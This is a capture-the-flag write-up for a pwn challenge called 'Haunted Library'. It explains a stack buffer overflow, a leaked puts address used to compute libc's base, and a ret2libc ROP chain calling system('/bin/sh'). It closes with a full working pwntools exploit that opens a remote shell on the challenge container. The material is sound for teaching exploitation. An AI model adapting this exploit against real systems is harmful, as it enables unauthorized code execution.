## Description

![alt text](HauntedLibrary.png)


points: 120
Docker image:
[https://drive.google.com/file/d/1kyZmNcftgcB6qfRnGF-QQPXFoibF0NV3/view?usp=drive_link](https://drive.google.com/file/d/1kyZmNcftgcB6qfRnGF-QQPXFoibF0NV3/view?usp=drive_link "smartCard-inline")

Players are given an ELF file, as well as the necessary setup files: libc.so.6, and ld-linux-x86-64.so.2.

The general exploit scenario is a program run in a remote docker container that allows players to view files in the same directory as the program, and also view the _contents of allowed_ files.

The exploit is a standard buffer-overflow into return-to-libc (ret2libc).

‌

‌

## Challenge

(hauntedlibrary.zip)

DEADFACE appear to be using this program as a way to let potential new recruits view info on their server, while restricting access to more important files…

I tried my hand at it, but i didnt get too far before hitting a wall. I do have some discoveries that might help you, though:

1\.) I dont think we’ll be able to put shellcode on the stack…

2\.) getting started was a nightmare! but I found a program that makes it wayyy easier: [https://github.com/io12/pwninit](https://github.com/io12/pwninit "smartCard-inline")

‌

‌

## Solution

‌

1\.) **Taking Inventory**

at this point, players are expected to download their provided files, and look at the challenge description, following the main github link provided:

![alt text](image(30).png)

‌

Here, they’ll be able to see that the pwninit program linked in github will auto-magically set up a pwn challenge for them if it has its own libc and ld files.

all they have to do is install it, then run ‘pwninit' in the same folder as their challenge and its files.

from here, they just need to make sure they’re working with the _patched version of their challenge exe.

‌

2\.) **Scoping Out The Program**

Now that we have everything set up and ready to exploit, we should run checksec on the challenge binary, so we can confirm basic exploit-ability, as well as play around with the program in order to find the actual vulnerability.

![alt text](CheckSecHaunted.png)

Here we can see that the main security-measure the program has is the NX bit, meaning executable code placed on the stack wont work. In other words, no free binsh on the stack, you gotta use ROP!

Next up, we take a look at the program, and see it can view and even display the contents of local files!

![alt text](hauntedLib.png)

3\.) **Wheres our exploit hiding?**

Here, we basically just play around with the program (or open it up in ghidra or gdb) until we can get it to crash from our input-- the important thing is that we have control over WHERE it crashed.

Jamming  a bunch of 'AAAA’s into the Check out book function seems to do the trick….

![alt text](crash.png)

And, taking a look at our coredump, we can see it crashed at 0x414141… so, AAAA…. cool, we have control over this region!

![alt text](image(31).png)

If we use cyclic, we can tell exactly how many bytes of padding our exploit will need, in order to completely control the return address…


![alt text](image(32).png)

'cyclic 100' gave me a long string of 100 characters, and it crashed here^

doing cyclic -l 0x6161617861616177   tells me I need  88 bytes of padding, or junk characters, before i have control over RIP.

Once i have this control, I can tell the program to go anywhere i want!

4\.) **Hunt for gold**

‌

Now that we can force the program to go anywhere, we want to hunt for gold-- anywhere in the program that might drop us  a shell, leak interesting information, etc.

The easiest way to hunt for gold, in my opinion, is to look in ghidra or ida pro.

![alt text](Symbols.png)

In the symbols tree we can see the name of some familiar functions like main, leave, peruse, checkout… but hey, what the heck is book\_of\_the_dead???  thats definitely not called anywhere normally.

Looking at its decompiled code in ghidra, we see that it leaks an address to gllibc’s implementation of puts…

so all we’d have to do is set the return pointer here, and bam! we get some new flavor text and a pointer….

![alt text](bookofthedead.png)


This is great! a pointer leak can be used to calculate the base-address of libc (that is, we’d know where in memory libc is).  If we’re able to do that, we’ll be able to find anything ELSE in libc, too… meaning fun stuff like system(/bin/sh)!


![alt text](testrun.png)

One look at the pointer being leaked, and the sheer length of the address tells us that this is definitely somewhere in memory, and not some puts closer to the program itself.

5\.) **The hard part-- MATH.**

‌

The pointer by itself cant be used immediately, however-- we CAN  use it to find _libc’s base address_, which we can give to pwntools to easily construct a rop chain.

looking back at what, exactly was leaked, we remember that it was specifically PUTS'   “live” address in libc that was leaked. but puts also has an address in the local libc we have downloaded, and we can actually check the binary for it like so:

![alt text](putsAddr.png)

We are interested in the simple, regular old puts@glibc, so the 0x82c80 addresses are the ones we want.

To sanity check if we’ve found the right address, we subtract this 0x82c80  address from whatever the leaked address is (the following output is done by my exploit program):

![alt text](calcs.png)

since libc base is page-aligned (ends in 000) we are given a strong indication that we have correctly found libc base!

6\.)  **Putting it all together**

‌

Now, when writing our exploit, the most important parts are:

1\.) Properly importing the binary and its libc into pwntools… this will ensure pwntools uses the proper files for exploitation. Here, technically the player could also just use hauntedlibrary_patched, and it would worked just as fine.

![alt text](pwntoolsImport.png)

2\.) Ensure we have code that gets the leaked pointer, calculates the libc_base, and feeds it to pwntools…

![alt text](everythingelse.png)

With libc.address set, we can simply search libc for anything we want.
here, we not only search for ‘/bin/sh', but once we’ve found it, we also simply do rop.system(/bin/sh), which will call that function with the provided argument!

and no extra work is required from us.

![alt text](image(33).png)

all we gotta do is send the chain.

Below is the proof of concept program being run, as well as its code:

![alt text](POC.png)

my full working-example exploit program is below:

```python
from pwn import *
import time
import os


### NOTE TO SELF: appears as though the errno shit works!!! it doesnt kill the program outright, but DOES appear to stop syscalls we dont like from executing.



# this is optional, it just allows for a split view using tmux, where we
# can see both the terminal and our exploit as it is run, in GDB.
context.update(terminal=['tmux', 'splitw', '-h'])

HOST = '172.17.0.2'
PORT = 7832


elf = context.binary = ELF('./hauntedlibrary')
libc = ELF('./libc.so.6')

context.binary

main = p64(0x401226)

old_puts = libc.sym.puts

bin_sh_offset = next(libc.search(b'/bin/sh'))

print('puts@plt: ' + hex(old_puts))

ret = p64(0x40101a)



# creating variables that have the locations of the libraries provided.
# we need to do this so we can force our program to be run exactly as it would in its native env.
LOADER = os.path.abspath('./ld-linux-x86-64.so.2')
VULN = os.path.abspath('./hauntedlibrary')
LIBC_DIR = os.path.abspath('./')


gdbscript = '''
break main
run
'''

# p = gdb.debug([LOADER, '--library-path', LIBC_DIR, VULN], gdbscript=gdbscript)
p = remote(HOST, PORT)








# found with cyclic 100
padding = b"A" * 88


book_of_the_dead = p64(0x40174f)

test_ret = p64(0xb0bacafe)


# clear input
p.clean()
# choose option 2, 'open a book' in order to cause overflow
p.sendline(b'2')
# clear output again.
# p.recv(800)
p.clean()

# send overflow to test ret addr
p.sendline(padding+book_of_the_dead+main)

p.recvuntil(b'puts(): ')
# grab 14 bytes- 12 for the addr, 2 for the 0x in front.
leakedAddr = p.recv(14).strip().decode()
leakedAddrConverted = int(leakedAddr, 16)

# the puts found by doing nm -D ./libc.so.6 in my dir.
puts = 0x82c80


libcBase = leakedAddrConverted - puts
print("Leaked Addr: "  + hex(leakedAddrConverted))
print("puts in local: " + hex(puts))
print("libc base:    " + hex(libcBase))
libc.address = libcBase

bin_sh = next(libc.search(b'/bin/sh'))


# setup ROP and give it the elf and libc files we set to use for finding gadgets and addresses.
rop = ROP([elf,libc])
# ask rop to try and call system(bin_sh)
rop.system(bin_sh)

# display the contents of our created rop chain, for debugging and sanity checking.
print(rop.dump())

p.clean()
p.sendline(b'2')
p.clean()
# actually send the properly formatted rop chain, after the padding, and a simple 'ret', which is used to comply with stack alignment issues in x64 bit.
# without the ret, the rop chain will crash here.
p.sendline(padding+ret+rop.chain())
# p.sendline(b'dogz')
p.interactive()
```